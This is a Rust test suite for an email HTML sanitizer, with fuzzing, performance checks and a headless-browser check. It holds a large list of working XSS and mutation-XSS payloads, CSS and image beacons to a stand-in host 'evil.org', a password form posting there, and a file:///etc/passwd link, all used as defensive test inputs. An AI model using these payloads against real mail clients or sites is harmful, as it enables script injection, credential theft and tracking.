//! Nothing in cleaned HTML may run, load or send anything. The result is read again by another parser
//! (that of `ammonia`), and compared with what is allowed.
use engage_core::mail::{clean, from_text};
use std::time::{Duration, Instant};

/// Time this thread worked, as others may use the computer too.
struct Work(Instant, Option<u64>);
impl Work {
    fn start() -> Work {
        Work(Instant::now(), Self::now())
    }
    fn now() -> Option<u64> {
        std::fs::read_to_string("/proc/thread-self/schedstat").ok()?.split(' ').next()?.parse().ok()
    }
    fn took(&self) -> Duration {
        self.1.zip(Self::now()).map_or(self.0.elapsed(), |(a, b)| Duration::from_nanos(b - a))
    }
}
const ATTACKS: &[&str] = &[
    "<script>alert(1)</script>", "<SCRIPT SRC=//evil.org/x.js></SCRIPT>", "<scr<script>ipt>alert(1)</scr</script>ipt>", "<img src=x onerror=alert(1)>",
    "<img src=\"x\"onerror=\"alert(1)\">", "<img/src=x/onerror=alert(1)>", "<body onload=alert(1)>", "<svg onload=alert(1)>", "<svg><script>alert(1)</script></svg>",
    "<svg><a xlink:href=\"javascript:alert(1)\"><text>x</text></a></svg>", "<svg><animate attributeName=href values=javascript:alert(1) /></svg>",
    "<svg><use href=\"data:image/svg+xml,<svg id=x onload=alert(1)>#x\"/></svg>", "<svg><style><img src=x onerror=alert(1)></style></svg>",
    "<math><mtext><table><mglyph><style><!--</style><img title=\"--&gt;&lt;img src=1 onerror=alert(1)&gt;\">",
    "<math><annotation-xml encoding=\"text/html\"><img src=x onerror=alert(1)></annotation-xml></math>",
    "<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>", "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\">",
    "<template><img src=x onerror=alert(1)></template>", "<select><iframe><img src=x onerror=alert(1)></iframe></select>", "<xmp><p title=\"</xmp><img src=x onerror=alert(1)>\">",
    "<a href=\"javascript:alert(1)\">x</a>", "<a href=\" &#14; javascript:alert(1)\">x</a>", "<a href=\"jav&#x09;ascript:alert(1)\">x</a>", "<a href=\"JaVaScRiPt:alert(1)\">x</a>",
    "<a href=\"java\nscript:alert(1)\">x</a>", "<a href=\"data:text/html,<script>alert(1)</script>\">x</a>", "<a href=\"vbscript:x\">x</a>", "<a href=\"file:///etc/passwd\">x</a>",
    "<a href=\"//evil.org\">x</a>", "<a href=\"/api/delete\">x</a>", "<a href=\"#x\" ping=\"https://evil.org\">x</a>", "<area href=\"javascript:x\"><map name=x></map>",
    "<iframe src=\"https://evil.org\"></iframe>", "<iframe srcdoc=\"<script>alert(1)</script>\"></iframe>", "<object data=\"https://evil.org\"></object>", "<embed src=\"https://evil.org\">",
    "<base href=\"https://evil.org/\">", "<meta http-equiv=refresh content=\"0;url=https://evil.org\">", "<link rel=stylesheet href=\"https://evil.org/x.css\">",
    "<style>@import 'https://evil.org/x.css'; body{background:url(https://evil.org)}</style>", "<div style=\"background:url(https://evil.org/x)\">x</div>",
    "<div style=\"background:u\\72l(https://evil.org/x)\">x</div>", "<div style=\"background:url&#40;https://evil.org/x)\">x</div>", "<div style=\"background-image:url(https://evil.org)\">x</div>",
    "<div style=\"background:image-set('https://evil.org/x' 1x)\">x</div>", "<div style=\"background:/**/url(https://evil.org/x)\">x</div>", "<div style=\"background:ur/**/l(https://evil.org/x)\">x</div>",
    "<div style=\"background:URL(https://evil.org/x);color:red\">x</div>", "<div style=\"background:url('a)b' https://evil.org\">x</div>", "<div style=\"background:url(a) url(https://evil.org/b)\">x</div>",
    "<div style=\"list-style:url(https://evil.org)\">x</div>", "<div style=\"content:url(https://evil.org)\">x</div>", "<div style=\"cursor:url(https://evil.org),auto\">x</div>",
    "<div style=\"position:fixed;top:0;left:0;width:100%;height:100%;z-index:9999\">x</div>", "<div style=\"position:/**/absolute\">x</div>", "<div style=\"width:expression(alert(1))\">x</div>",
    "<div style=\"width:exp/**/ression(alert(1))\">x</div>", "<div style=\"behavior:url(x.htc);-moz-binding:url(x)\">x</div>", "<div style=\"--x:url(https://evil.org);color:var(--x)\">x</div>",
    "<div style=\"color:red;}@import 'https://evil.org';{\">x</div>", "<div style='font-family:\"</style><script>alert(1)</script>\"'>x</div>", "<div style=\"font-family:'url(https://evil.org)'\">x</div>", "<div style=\"color:env(x);width:attr(data-x)\">x</div>",
    "<div style=\"transform:translate(-100px,-100px);animation:x 1s;transition:all 1s;filter:blur(1px)\">x</div>", "<div style=\"font:1px 'a;position:fixed\">x</div>",
    "<img src=\"https://evil.org/x\" srcset=\"https://evil.org/y 2x\">", "<img srcset=\"https://evil.org/y 2x\">", "<img src=\"data:image/svg+xml;base64,PHN2Zz4=\">", "<img src=\"data:text/html;base64,PHN2Zz4=\">",
    "<img src=\"javascript:alert(1)\">", "<img lowsrc=\"https://evil.org\" dynsrc=\"https://evil.org\" longdesc=\"https://evil.org\" usemap=\"#x\">", "<img data-src=\"https://evil.org/own\">",
    "<picture><source srcset=\"https://evil.org\"><img src=x></picture>", "<video poster=\"https://evil.org\" src=\"https://evil.org\" autoplay></video>", "<audio src=\"https://evil.org\" autoplay>",
    "<table background=\"https://evil.org\"><tr><td background=\"https://evil.org\">x</td></tr></table>", "<body background=\"https://evil.org\">x</body>",
    "<form action=\"https://evil.org\"><input name=password><button formaction=\"https://evil.org\">Sign in</button></form>", "<input type=image src=\"https://evil.org\">",
    "<textarea><img src=x onerror=alert(1)></textarea>", "<a href=\"https://ok.org\" target=\"_self\" rel=\"opener\" id=\"root\" name=\"x\" class=\"dialog\" onclick=\"x()\">x</a>",
    "<p id=app class=modal contenteditable autofocus tabindex=1 accesskey=x data-quoted=evil data-action=delete>x</p>", "<details open ontoggle=alert(1)>x</details>", "<marquee onstart=alert(1)>x</marquee>",
    "<div data-src=\"javascript:x\" src=\"https://evil.org\">x</div>", "<!--><script>alert(1)</script>-->", "<!--[if mso]><script>alert(1)</script><![endif]-->", "<![CDATA[<script>alert(1)</script>]]>",
    "<?xml version=\"1.0\"?><script>alert(1)</script>", "<a href=\"https://ok.org/&quot; onclick=&quot;x\">x</a>", "\0<scr\0ipt>alert(1)</script>", "<plaintext><script>alert(1)</script>",
    "<frameset><frame src=\"https://evil.org\"></frameset>", "<applet code=x></applet>", "<portal src=\"https://evil.org\"></portal>", "<custom-element onclick=x()>x</custom-element>",
    "<title><img src=x onerror=alert(1)></title>", "<isindex action=javascript:alert(1)>", "<table><td><style><!--</td></style><img src=x onerror=alert(1)>-->",
];

/// Reads the result as a browser does, and fails with anything that is not known to be harmless.
fn check(html: &str, input: &str) {
    let fail = |why: String| -> ! { panic!("{why}\nin  {input:.500}\nout {html:.2000}") };
    let mut rest = html;
    while let Some(at) = rest.find('<') {
        if rest[..at].contains('>') {
            fail("a lonely >".into());
        }
        rest = &rest[at + 1..];
        let Some(end) = rest.find('>') else { fail("no end".into()) };
        let tag = &rest[..end];
        rest = &rest[end + 1..];
        if let Some(name) = tag.strip_prefix('/') {
            assert!(name.bytes().all(|b| b.is_ascii_alphanumeric()), "{name}");
            continue;
        }
        let (name, mut attrs) = tag.split_once(' ').unwrap_or((tag, ""));
        let known = "a abbr address article aside b bdi bdo big blockquote br caption center cite code col colgroup dd del details dfn div dl dt em figcaption figure font footer h1 h2 h3 h4 h5 h6 \
                     header hr i img ins kbd li main mark nav ol p pre q s samp section small span strike strong sub summary sup table tbody td tfoot th thead time tr tt u ul var wbr";
        if !known.split_whitespace().any(|k| k == name) {
            fail(format!("element {name}"));
        }
        while !attrs.is_empty() {
            let Some((key, value)) = attrs.split_once("=\"") else { fail(format!("attribute {attrs}")) };
            let (value, later) = value.split_once('"').unwrap();
            attrs = later.trim_start();
            let v = value.replace("&amp;", "&").to_lowercase();
            let ok = match key {
                "href" => name == "a" && ["http://", "https://", "mailto:", "tel:"].iter().any(|s| v.starts_with(s)),
                "data-src" => name == "img" && ["http://", "https://", "cid:", "data:image/png;base64,", "data:image/gif;base64,", "data:image/jpeg;base64,"].iter().any(|s| v.starts_with(s)),
                "target" => v == "_blank",
                "rel" => v == "noopener noreferrer",
                "data-quoted" => v.is_empty() || v == "evil",
                "style" => {
                    let bad = ["url", "expression", "position", "import", "image", "\\", "/*", "script", "var(", "attr(", "env(", "behavior", "binding", "z-index", "transform", "animation", "filter", "@", "content"];
                    !bad.iter().any(|b| v.contains(b))
                }
                "align" | "alt" | "bgcolor" | "border" | "cellpadding" | "cellspacing" | "color" | "colspan" | "dir" | "face" | "height" | "hspace" | "lang" | "noshade" | "nowrap" | "reversed"
                | "rowspan" | "size" | "span" | "start" | "title" | "type" | "valign" | "vspace" | "width" => true,
                _ => false,
            };
            if !ok {
                fail(format!("{key}={value}"));
            }
        }
    }
    let again = ammonia::Builder::default().add_generic_attributes(["style"]).clean(html).to_string();
    assert!(!again.contains("alert(1)") || !again.contains("<script"), "{again}");
}

#[test]
fn known_attacks() {
    for a in ATTACKS {
        for html in [a.to_string(), format!("<table><tr><td>{a}</td></tr></table>"), format!("<svg><p>{a}"), format!("<p>before {a} after</p>"), format!("<noscript>{a}</noscript>")] {
            let c = clean(&html);
            check(&c.html, &html);
            // The own result changes nothing more, so no trick waits for a second reading.
            check(&clean(&c.html).html, &c.html);
            for p in &c.pictures {
                assert!(p.starts_with("http"), "{p}");
            }
        }
    }
    check(&from_text(&ATTACKS.join("\n")), "as text");
}
#[test]
fn what_stays() {
    let same = |h: &str| assert_eq!(clean(h).html, h);
    same(r##"<table width="600" cellpadding="0" bgcolor="#ffffff"><tbody><tr><td align="center" style="padding:10px 0;color:rgb(1, 2, 3)">x</td></tr></tbody></table>"##);
    same(r#"<font color="red" size="2" face="Arial">x</font><hr><h2 style="font:bold 12px/1.4 'Segoe UI',sans-serif">y</h2>"#);
    same("a &amp; b &lt;c&gt; ä 你");
    let c = clean(r#"<body style="background:#eee"><a href="www.example.org">w</a><a href="MAILTO:a@b.org">m</a><a href="tel:+123">t</a><img src="//x.org/a.png"><img src=cid:abc%40x><img src="https://x.org/a.png">"#);
    assert_eq!(c.html, r#"<div style="background:#eee"><a href="http://www.example.org/" target="_blank" rel="noopener noreferrer">w</a><a href="mailto:a@b.org" target="_blank" rel="noopener noreferrer">m</a><a href="tel:+123" target="_blank" rel="noopener noreferrer">t</a><img data-src="https://x.org/a.png"><img data-src="cid:abc%40x"><img data-src="https://x.org/a.png"></div>"#);
    assert_eq!((c.pictures, c.inline), (vec!["https://x.org/a.png".to_string()], vec!["abc@x".to_string()]));
    let gif = "data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==";
    assert!(clean(&format!("<img src='{gif}'>")).html.contains(gif));
    assert!(!clean(&format!("<img src='data:image/png;base64,{}'>", "A".repeat(200_000))).html.contains("data-src"));
    // The colour next to a picture, and calculated widths.
    assert_eq!(clean("<p style=\"background:url(x)color:position:fixed;color:red\">x</p>").html, "<p style=\"color:red\">x</p>");
    assert_eq!(clean("<p style=\"background: url(x) #fff; width: calc(100% - 10px); COLOR: Red !important\">x</p>").html, r#"<p style="background:#fff;width:calc(100% - 10px);color:Red !important">x</p>"#);
}
#[test]
fn attributes_that_stay() {
    for h in [
        r#"<blockquote type="a">x</blockquote>y"#, r#"<table border="1" cellspacing="2"><colgroup span="2"><col span="2"></colgroup><tbody><tr><td colspan="2" rowspan="3" nowrap="" valign="top">x</td></tr></tbody></table>"#,
        r##"<hr color="#eee" noshade="" size="1">"##, r#"<ul type="square"><li type="disc">x</li></ul><ol start="3" type="a" reversed=""><li>x</li></ol>"#, r#"<img alt="b" border="0" hspace="1" vspace="2">"#,
        r#"<p align="center" lang="de" dir="rtl" title="t" width="1" height="2">x</p>"#,
    ] {
        assert_eq!(clean(h).html, h);
    }
    // Of other elements, or too long.
    assert_eq!(clean(&format!("<p colspan=2 href=https://x.org src=https://x.org type=x class=c id=i name=n title='{}'>x</p>", "t".repeat(3000))).html, "<p>x</p>");
}
/// The style after cleaning.
fn style(s: &str) -> String {
    let h = clean(&format!("<p style=\"{}\">x</p>", s.replace('"', "&quot;"))).html;
    h.strip_prefix("<p style=\"").and_then(|h| h.strip_suffix("\">x</p>")).unwrap_or_default().replace("&quot;", "\"")
}
#[test]
fn styles() {
    for s in [
        "border:0", "border-top:1px solid red", "border-left-width:1px", "border-right-style:dotted", "border-bottom-color:red", "border-width:1px", "border-style:solid", "border-color:red", "border-top-left-radius:3px", "border-bottom-right-radius:3px", "border-radius:3px",
        "margin-left:1px", "padding-bottom:1px", "font-size:1px", "font-weight:bold", "text-decoration-line:underline", "text-align:center", "color:rgba(1, 2, 3, .5)", "width:calc((1px + 2px) * 3)", "width:min(100%, max(1px, 2px))",
        "font-family:\"a (b) : c, d\"", "font-family:'it\"s',\"it's\"", "font-family:a-b_c1,Arial", "color:red;width:1px",
    ] {
        assert_eq!(style(s), s);
    }
    for (s, kept) in [
        ("border-middle:1px;border-top-left:1px;border-top-size:1px;border-spam:1px;margin-middle:1px;font-feature-settings:x;text-shadow:x;mask:x;position:fixed;top:0;z-index:9", ""),
        ("color:red;;width:;:x;novalue;COLOR : blue", "color:red;color:blue"), ("font-family:'a;b';color:red", "color:red"), ("font-family:'a;color:red", ""), ("width:calc(1px;color:red", ""), ("width:1px);color:red", "color:red"), ("color:red);width:1px", "width:1px"),
        ("width:foo(1px)", ""), ("width:element(#x)", ""), ("width:a-calc(1px)", ""), ("width:a_calc(1px)", ""), ("width:1calc(1px)", ""), ("width:foo(1px", ""), ("width:calc(foo(1px)", ""), ("color:a\\b", ""), ("width:calc(1px))", ""), ("width:((1px)", ""), ("font-family:'a' b'", ""),
        ("color:red/*;width:1px*/;height:1px", "color:red;height:1px"), ("color:red;/*width:1px", "color:red"), ("background:url(x", ""), ("background:url(x) red URL(y) top", "background:red   top"), ("background-color:url(x) red", ""), ("color:re\nd", "color:re d"),
    ] {
        assert_eq!(style(s), kept, "{s}");
    }
    // Not without end, and never half a value.
    let long = |n: usize| (0..n).map(|i| format!("width:{}px", 1000 + i)).collect::<Vec<_>>().join(";");
    assert_eq!(style(&long(200)), long(200));
    let cut = style(&long(5000));
    assert!(cut.len() == 3990 && long(5000).starts_with(&cut), "{}", cut.len());
    assert_eq!(style(&format!("font-family:{};color:red", "a".repeat(5000))), "color:red");
}
#[test]
fn readable_text() {
    let t = |h: &str| clean(h).text;
    assert_eq!(t("<p>one</p><p>two<br>three</p><ul><li>a</li><li>b</li></ul>"), "one\n\ntwo\nthree\n\na\nb");
    assert_eq!(t("<table><tr><td>a</td><td>b</td></tr><tr><td>c</td></tr></table>"), "a b\nc");
    assert_eq!(t("a \n  b<pre>x\n  y</pre>"), "a b\nx\n  y");
    assert_eq!(t("<div style='display: none'>no</div>yes<style>x</style><!-- c -->"), "yes");
    assert_eq!(from_text("See https://x.org/a?b=1&c. <b>"), "<div style=\"white-space:pre-wrap\">See <a href=\"https://x.org/a?b=1&amp;c\" target=\"_blank\" rel=\"noopener noreferrer\">https://x.org/a?b=1&amp;c</a>. &lt;b&gt;</div>");
    assert!(from_text("new\n\n> old").contains("<div data-quoted=\"\">&gt; old</div>"));
}
/// Input for which the time of a careless reader grows with the square of the length.
#[test]
fn never_too_slow() {
    let n = 300_000;
    for (name, html) in [
        ("deep", "<div>".repeat(n)),
        ("deep and closed", "<div>".repeat(n) + &"</div>".repeat(n)),
        ("formatting", (0..n).map(|i| format!("<font size={i}>")).collect::<String>() + &"<p>x".repeat(n)),
        ("misnested", "<a><b><i><p>x</b></a>".repeat(n / 4)),
        ("tables", "<table><tr><td>".repeat(n / 3)),
        ("text in tables", "<table>x".repeat(n / 3)),
        ("attributes", format!("<p {}>", (0..n).map(|i| format!("a{i} ")).collect::<String>())),
        ("attributes without spaces", format!("<p {}>", (0..n).map(|i| format!("a{i}=''")).collect::<String>())),
        ("attributes with /", format!("<p {}>", (0..n).map(|i| format!("a{i}/")).collect::<String>())),
        ("body attributes", (0..n).map(|i| format!("<body a{i}=1>")).collect()),
        ("style", format!("<p style=\"{}\">x</p>", "color:red;".repeat(n))),
        ("comments", "<!--".repeat(n)),
        ("open tags", "<".repeat(n * 5)),
        ("select", "<select><option>".repeat(n / 3)),
        ("quotes", "<blockquote type=cite>x".repeat(n / 5)),
        ("many quotes", "<blockquote type=cite>On 5 Jan a@b.org wrote:</blockquote>".repeat(n / 15)),
        ("borders", "<div style='border:none;border-top:solid red 1pt'>From: a<br>Sent: b<br>To: c".repeat(n / 20)),
        ("pictures", (0..n / 8).map(|i| format!("<img src=http://x.org/{i}>")).collect()),
        ("end tags", "</p>".repeat(n)),
        ("entities", "&#1;&amp;&lt".repeat(n / 2)),
        ("large", "<p>".to_string() + &"x".repeat(20_000_000)),
        ("svg", "<svg><g>".repeat(n / 3)),
        ("templates", "<template>".repeat(n / 3)),
    ] {
        let start = Work::start();
        let c = clean(&html);
        let took = start.took();
        assert!(took < Duration::from_secs(4), "{name} took {took:?}");
        assert!(c.html.len() < 1_500_000 && c.text.len() <= 1_000_003, "{name}");
        check(&c.html, name);
        if took > Duration::from_millis(500) {
            println!("{name}: {took:?}");
        }
    }
}

/// Pieces of HTML in any order. The checks are the same as for the known attacks.
#[test]
fn any_html() {
    let pieces = [
        "<", ">", "\"", "'", "/", "=", " ", "\n", "\0", "&", ";", "x", "&lt;", "&#x3c;", "&quot;", "<!--", "-->", "--!>", "<![CDATA[", "]]>", "<!doctype html>", "<?x", "</", "/>", "<p title=\"", "<a href=\"", "<a href='javascript:alert(1)'>", "<img src=x onerror=alert(1)>",
        "<img src=\"https://evil.org/", "<svg>", "</svg>", "<math>", "</math>", "<mtext>", "<mglyph>", "<mi>", "<annotation-xml encoding='text/html'>", "<foreignObject>", "<desc>", "<title>", "</title>", "<style>", "</style>", "<script>", "</script>", "alert(1)", "<noscript>",
        "</noscript>", "<template>", "</template>", "<select>", "</select>", "<option>", "<table>", "</table>", "<tr>", "<td>", "<caption>", "<colgroup>", "<form>", "</form>", "<input type=image src=https://evil.org/>", "<button formaction=javascript:x>", "<textarea>", "</textarea>",
        "<xmp>", "</xmp>", "<plaintext>", "<iframe>", "</iframe>", "<body onload=alert(1)>", "<html onclick=x>", "<b>", "</b>", "<a>", "</a>", "<font color=\"", "<p>", "</p>", "<li>", "<nobr>", "<br>", "</br>", "<div style=\"", "color:red", "background:url(https://evil.org/)", "/*", "*/",
        "\\75 rl(https://evil.org)", "u\\rl(//evil.org)", "position:fixed", ":", "(", ")", "data-src=\"javascript:x\"", " data-quoted=\"\"", " onmouseover=alert(1) ", "srcset='https://evil.org 1x' ", "<blockquote type=cite>", "<div class=gmail_quote>", "<div id=divRplyFwdMsg>",
        "From: a<br>Sent: b<br>To: c", "On 5 Jan a@b.org wrote:", "\u{2028}", "ä",
    ];
    let mut n = 0x1234_5678_9abc_def1u64;
    let mut below = |max: usize| {
        n ^= n << 13;
        n ^= n >> 7;
        n ^= n << 17;
        (n % max as u64) as usize
    };
    let rounds = std::env::var("ROUNDS").ok().and_then(|r| r.parse().ok()).unwrap_or(60_000);
    for _ in 0..rounds {
        let html: String = (0..below(25) + 1).map(|_| pieces[below(pieces.len())]).collect();
        let c = clean(&html);
        check(&c.html, &html);
        check(&clean(&c.html).html, &c.html);
        assert!(c.quoted_at.is_none_or(|q| q > 0 && c.text.is_char_boundary(q)), "{html}");
    }
}

/// What a browser makes of it, which is what counts. It gets the results without the closed frame of the app.
/// `CHROMIUM=/run/current-system/sw/bin/chromium cargo test -p engage-core --test mail_html browser`
#[test]
fn browser() {
    use std::{io::{Read, Write}, net::TcpListener, process::Command, sync::{Arc, Mutex}};
    let Ok(chromium) = std::env::var("CHROMIUM") else {
        println!("skipped, as CHROMIUM is not set");
        return;
    };
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let asked = Arc::new(Mutex::new(vec![]));
    let pages: Arc<Mutex<String>> = Arc::default();
    let (log, page) = (asked.clone(), pages.clone());
    std::thread::spawn(move || {
        for mut s in listener.incoming().flatten() {
            let (log, page) = (log.clone(), page.clone());
            // Browsers open connections that they do not use yet.
            std::thread::spawn(move || {
                let mut b = [0; 4000];
                let n = s.read(&mut b).unwrap_or(0);
                if n == 0 {
                    return;
                }
                let path = String::from_utf8_lossy(&b[..n]).split(' ').nth(1).unwrap_or_default().to_string();
                let body = if path == "/page" { page.lock().unwrap().clone() } else { String::new() };
                log.lock().unwrap().push(path);
                let _ = write!(s, "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}", body.len());
            });
        }
    });
    // `frame_only`: what is not cleaned could take the whole page away.
    let visit = |parts: Vec<String>, frame_only: bool| {
        // Written by a script into a frame of its own, so that one cannot close the next.
        let list: Vec<String> = parts.iter().map(|p| serde_json::to_string(p).unwrap().replace('<', "\\u003c")).collect();
        *pages.lock().unwrap() = format!("<!doctype html><body><script>[{}].forEach(h=>{{const f=document.createElement('iframe');document.body.append(f);\
            f.contentDocument.open();f.contentDocument.write('<!doctype html><body>'+h);f.contentDocument.close();\
            if(!{frame_only}){{const d=document.createElement('div');d.innerHTML=h;document.body.append(d)}}}});setTimeout(()=>fetch('/done'),3000)</script>", list.join(","));
        asked.lock().unwrap().clear();
        let home = tempfile::tempdir().unwrap();
        let mut browser = Command::new(&chromium)
            .args(["--headless", "--no-sandbox", "--disable-gpu", "--remote-debugging-port=0", &format!("--user-data-dir={}", home.path().display()), &format!("http://127.0.0.1:{port}/page")])
            .stderr(std::process::Stdio::null())
            .spawn()
            .unwrap();
        let start = Instant::now();
        while start.elapsed() < Duration::from_secs(40) && !asked.lock().unwrap().iter().any(|p| p == "/done") {
            std::thread::sleep(Duration::from_millis(100));
        }
        browser.kill().unwrap();
        browser.wait().unwrap();
        let mut all = asked.lock().unwrap().clone();
        assert!(all.iter().any(|p| p == "/done"), "the browser did not finish: {all:?}");
        all.retain(|p| !["/page", "/done", "/favicon.ico"].contains(&p.as_str()));
        all
    };
    // `fetch(1)` asks for `/1`, so the server sees that a script ran.
    let here = |a: &str| a.replace("https://evil.org", &format!("http://127.0.0.1:{port}/evil")).replace("alert(1)", "fetch(1)");
    let dirty = visit(ATTACKS.iter().map(|a| here(a)).collect(), true);
    assert!(dirty.iter().any(|p| p == "/1") && dirty.iter().any(|p| p.starts_with("/evil")), "the test itself does not work: {dirty:?}");
    println!("not cleaned: {} requests", dirty.len());
    let clean_ones = ATTACKS.iter().flat_map(|a| [here(a), format!("<svg><p>{}", here(a)), format!("<table>{}", here(a)), format!("<noscript>{}</noscript>", here(a))]).map(|a| clean(&a).html).collect();
    assert_eq!(visit(clean_ones, false), Vec::<String>::new());
}

#[test]
fn addresses_of_links_and_pictures() {
    let href = |u: &str| clean(&format!("<a href=\"{u}\">x</a>")).html.contains(" href=");
    assert!(href(" www.x.org") && href("&nbsp;https://x.org") && href("&#1;https://x.org") && !href("wwwx.org"));
    let inline = |u: &str| clean(&format!("<img src=\"{u}\">")).inline;
    assert_eq!((inline(" CID:a%20b%zz"), inline("&#1;cid:%"), inline("cid:%ff")), (vec!["a b%zz".to_string()], vec!["%".to_string()], vec!["%ff".to_string()]));
    for bad in ["cid:".to_string(), "cid:a&#1;b".into(), format!("cid:{}", "a".repeat(1000))] {
        assert!(inline(&bad).is_empty() && !clean(&format!("<img src=\"{bad}\">")).html.contains("data-src"), "{bad}");
    }
    assert_eq!(inline(&format!("cid:{}", "a".repeat(999))).len(), 1);
    // Each once, and not without end.
    let c = clean(&"<img src=cid:a><img src=http://x.org/a>".repeat(3));
    assert_eq!((c.inline.len(), c.pictures.len(), c.html.matches("data-src").count()), (1, 1, 6));
    for (kind, inline, pictures) in [("cid:", 1000, 0), ("http://x.org/", 0, 1000)] {
        let c = clean(&(0..1500).map(|i| format!("<img src={kind}{i}>")).collect::<String>());
        assert_eq!((c.inline.len(), c.pictures.len()), (inline, pictures));
    }
}
#[test]
fn when_something_is_missing() {
    for all in ["", "<p>x</p>", &"<b>x</b>".repeat(60_000)] {
        assert!(!clean(all).cut);
    }
    // Too long, too many elements, seen early or only at the end, too much text for the tags.
    let hidden = format!("<!--{}--><p>x</p>", "x".repeat(6_000_000));
    for (name, html) in [("long", hidden), ("early", "<svg>".to_string() + &"<g/>".repeat(150_000)), ("at the end", "<p>".repeat(100_001)), ("output", "<p>x</p>".repeat(90_000) + &"y".repeat(400_000))] {
        assert!(clean(&html).cut, "{name}");
    }
    // Each link gets longer by what is added to it.
    let links = clean(&"<a>x</a>".repeat(90_000));
    assert!(links.cut && links.html.len() < 1_100_000, "{}", links.html.len());
    // Elements that are closed do not count as open.
    assert_eq!(clean(&"<b>x</b>".repeat(600)).html, "<b>x</b>".repeat(600));
    assert_eq!(clean("<noscript><p>x</p></noscript>").html, "<p>x</p>");
}
#[test]
fn text_of_a_mail() {
    let t = |h: &str| clean(h).text;
    assert_eq!(t("<p hidden>no</p><p style='VISIBILITY : hidden'>no</p><p style='color:red'>a</p><b title=hidden>b</b>"), "a\n\nb");
    // Exactly as long as the shortest that is looked at.
    assert_eq!(t("<p style='display:none'>no</p>yes"), "yes");
    assert_eq!(t("a<pre>\n\n\n\n\n  b \n c</pre>d<br><br><br><br><br>e"), "a\n\n\n  b \n c\nd\n\n\ne", "spaces stay in it");
    assert_eq!(t("<pre>x</pre>a\n  b"), "x\na b", "after it, spaces are one again");
    assert_eq!(t("<pre> x</pre><pre>a  b\tc</pre>"), "x\na  b\tc");
    assert_eq!(t("<h1>a</h1>b<blockquote>c</blockquote>d<div>e</div>f<section>g</section>h"), "a\n\nb\nc\n\nd\ne\nf\ng\nh");
    // New text after the quoted one, on the same level or outside.
    let quoted = |h: &str| { let c = clean(h); c.quoted_at.map(|i| c.text[i..].to_string()) };
    assert_eq!(quoted("new<div><blockquote type=cite>old <b>text</b></blockquote></div> "), Some("old text".into()));
    assert_eq!(quoted("new<div><blockquote type=cite>old</blockquote></div>more"), None);
    assert_eq!(quoted("new<blockquote type=cite>old<blockquote type=cite>older</blockquote>and</blockquote>"), Some("old\nolder\n\nand".into()));
}
/// Elements in the wrong order are put right as the standard says. `ammonia` has a tree of its own to compare with.
#[test]
fn the_same_tree_as_others() {
    let pieces = [
        "<b>", "</b>", "<i>", "</i>", "<a>", "</a>", "<p>", "</p>", "<div>", "</div>", "<table>", "</table>", "<tr>", "</tr>", "<td>", "</td>", "<th>", "<caption>", "<tbody>", "<col>", "<ul>", "</ul>", "<li>", "<dl>", "<dd>", "<dt>", "<h1>", "</h1>", "<h2>", "<font>", "</font>",
        "<pre>", "</pre>", "<br>", "</br>", "<hr>", "<img>", "<form>", "</form>", "<button>", "</button>", "<svg>", "</svg>", "<math>", "</math>", "<select>", "</select>", "<style>", "</style>", "<!-- c -->", "<![CDATA[", "]]>", "x", " y ", "z",
    ];
    let known = "a b br caption col colgroup dd div dl dt font h1 h2 hr i img li p pre table tbody td th tr ul";
    let mut theirs = ammonia::Builder::default();
    theirs.tags(known.split(' ').collect()).clean_content_tags(["svg", "math", "select", "style"].into()).link_rel(Some("noopener noreferrer")).set_tag_attribute_value("a", "target", "_blank");
    let mut n = 0x0dd0_1234_5678_9abcu64;
    let mut below = |max: usize| {
        n ^= n << 13;
        n ^= n >> 7;
        n ^= n << 17;
        (n % max as u64) as usize
    };
    for _ in 0..4000 {
        // Without a doctype, a page has old rules for tables. Begun with something, as spaces before it are not in the body.
        let html = "<!doctype html><div>-".to_string() + &(0..below(20) + 2).map(|_| pieces[below(pieces.len())]).collect::<String>();
        // Twice, as ours is read again too: without `<button>`, some elements have another place.
        assert_eq!(clean(&html).html, theirs.clean(&theirs.clean(&html).to_string()).to_string(), "{html}");
    }
}
#[test]
fn odd_pages() {
    assert_eq!(clean("<body bgcolor=red align=left>a<body bgcolor=blue dir=rtl>b").html, r#"<div bgcolor="red" align="left" dir="rtl">ab</div>"#);
    assert_eq!(clean("a<![CDATA[b]]>c").html, "ac");
    assert_eq!(clean("<svg><![CDATA[<a></svg>]]></svg>x").html, "x");
    // After too much work, what was read before is still there.
    let c = clean(&("<p>begin</p>".to_string() + &"<font size=1>".repeat(100_000)));
    assert!(c.cut && c.text.starts_with("begin"));
}
